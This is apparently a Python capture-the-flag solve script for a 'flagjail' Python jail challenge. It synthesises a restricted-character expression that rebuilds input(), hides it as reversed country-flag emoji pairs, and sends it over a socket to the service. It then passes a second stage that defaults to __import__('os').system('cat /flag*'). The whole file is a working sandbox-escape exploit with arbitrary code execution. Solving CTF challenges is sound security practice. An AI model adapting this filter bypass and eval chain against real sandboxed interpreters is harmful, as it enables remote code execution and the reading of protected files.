#!/usr/bin/env python3
"""Generate and send the non-TTY flagjail payload."""

import argparse
import ast
import re
import socket
from pathlib import Path


FALSE = "((0)in())"
ONE = "((0)is(0))"


def number(n: int) -> str:
    if n == 10:
        return "0xa"
    if n == 11:
        return f"(0xa+{ONE})"
    return "(" + "+".join([ONE] * n) + ")"


def save_attr(attr: str, iterable: str, filters=()) -> str:
    """Exhaust a generator that saves every matching item on help.<attr>."""
    conditions = "".join(f"if({condition})" for condition in filters)
    return (
        f"...in(((0)in(0jfor(help.{attr})in(_.splitlines())))"
        f"+0jfor(_)in({iterable}){conditions})"
    )


def exact_length(n: int) -> list[str]:
    return [
        f"_.center({number(n)})is(_)",
        f"(_.center({number(n + 1)})is(_))is({FALSE})",
    ]


def make_decoded_expression() -> str:
    public = [f"((help.__)in(_))is({FALSE})"]
    dunder = ["(help.__)in(_)"]

    steps = [
        # Last dict namespace key is "__doc__", whose last character is "_".
        save_attr("_", "dict.__dict__"),
        save_attr("__", "help._"),
        # Select useful dict method names by exact length and underscore use.
        save_attr("___", "dict.__dict__", exact_length(7) + public),   # popitem
        save_attr("____", "dict.__dict__", exact_length(6) + public),  # update
        save_attr("_____", "dict.__dict__", exact_length(8) + dunder), # __init__
        save_attr("______", "dict.__dict__", exact_length(10) + public),
        save_attr("_______", "dict.__dict__", exact_length(5) + public), # clear
        # Intersections/differences of those strings spell "input".
        save_attr(
            "________",
            "help.___",
            ["(_)in(help.___)", "(_)in(help._____)",
             f"((_)in(help.____))is({FALSE})"],
        ),
        save_attr(
            "_________",
            "help._____",
            ["(_)in(help._____)", f"((_)in(help.___))is({FALSE})",
             f"((_)in(help._))is({FALSE})"],
        ),
        save_attr(
            "__________",
            "help.___",
            ["(_)in(help.___)", "(_)in(help.____)",
             f"((_)in(help._____))is({FALSE})",
             f"((_)in(help.______))is({FALSE})"],
        ),
        save_attr(
            "___________",
            "help.____",
            ["(_)in(help.____)", f"((_)in(help.___))is({FALSE})",
             f"((_)in(help._))is({FALSE})",
             f"((_)in(help._______))is({FALSE})"],
        ),
        save_attr(
            "____________",
            "help.___",
            ["(_)in(help.___)", "(_)in(help._____)", "(_)in(help.____)"],
        ),
    ]

    input_name = "+".join(f"help.{'_' * n}" for n in range(8, 13))
    # Resolve input, read an unrestricted second line, and evaluate it.
    final = f"eval(eval({input_name})())"
    return "(" + ")or(".join(steps + [final]) + ")"


def load_flag_map() -> dict[str, str]:
    source = Path(__file__).with_name("flags.py").read_text()
    flags = ast.literal_eval(source.split("=", 1)[1].strip())
    return {
        "".join(chr(ord(char) - 0x1F1E6 + ord("a")) for char in flag): flag
        for flag in flags
    }


def encode(expression: str) -> str:
    """Reverse the expression and replace every letter pair with its flag."""
    country_flags = load_flag_map()
    result = []
    reversed_expression = expression[::-1]
    index = 0

    while index < len(reversed_expression):
        char = reversed_expression[index]
        if "a" <= char <= "z":
            pair = reversed_expression[index:index + 2]
            if pair not in country_flags:
                raise ValueError(f"unencodable pair {pair!r} at {index}")
            result.append(country_flags[pair])
            index += 2
        elif char in "(0)+._":
            result.append(char)
            index += 1
        else:
            raise ValueError(f"unencodable character {char!r}")

    payload = "".join(result)

    # Ensure each decoded letter run is composed of valid reversed countries.
    for run in re.findall(r"[a-z]+", expression):
        raw_run = run[::-1]
        assert len(raw_run) % 2 == 0
        assert all(
            raw_run[i:i + 2] in country_flags
            for i in range(0, len(raw_run), 2)
        )
    return payload


def receive_until(sock: socket.socket, marker: bytes) -> bytes:
    data = b""
    while marker not in data:
        chunk = sock.recv(4096)
        if not chunk:
            break
        data += chunk
    return data


def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument("host", nargs="?", default="127.0.0.1")
    parser.add_argument("port", nargs="?", type=int, default=5606)
    parser.add_argument(
        "--stage2",
        default="__import__('os').system('cat /flag*')",
        help="unfiltered Python sent to the synthesized input()",
    )
    args = parser.parse_args()

    expression = make_decoded_expression()
    payload = encode(expression)
    print(f"decoded={len(expression)} chars, wire={len(payload.encode())} bytes")

    with socket.create_connection((args.host, args.port), timeout=10) as sock:
        sock.settimeout(10)
        print(receive_until(sock, b"> ").decode(errors="replace"), end="")
        sock.sendall(payload.encode() + b"\n" + args.stage2.encode() + b"\n")
        output = b""
        while True:
            try:
                chunk = sock.recv(65536)
            except TimeoutError:
                break
            if not chunk:
                break
            output += chunk
    print(output.decode(errors="replace"), end="")


if __name__ == "__main__":
    main()
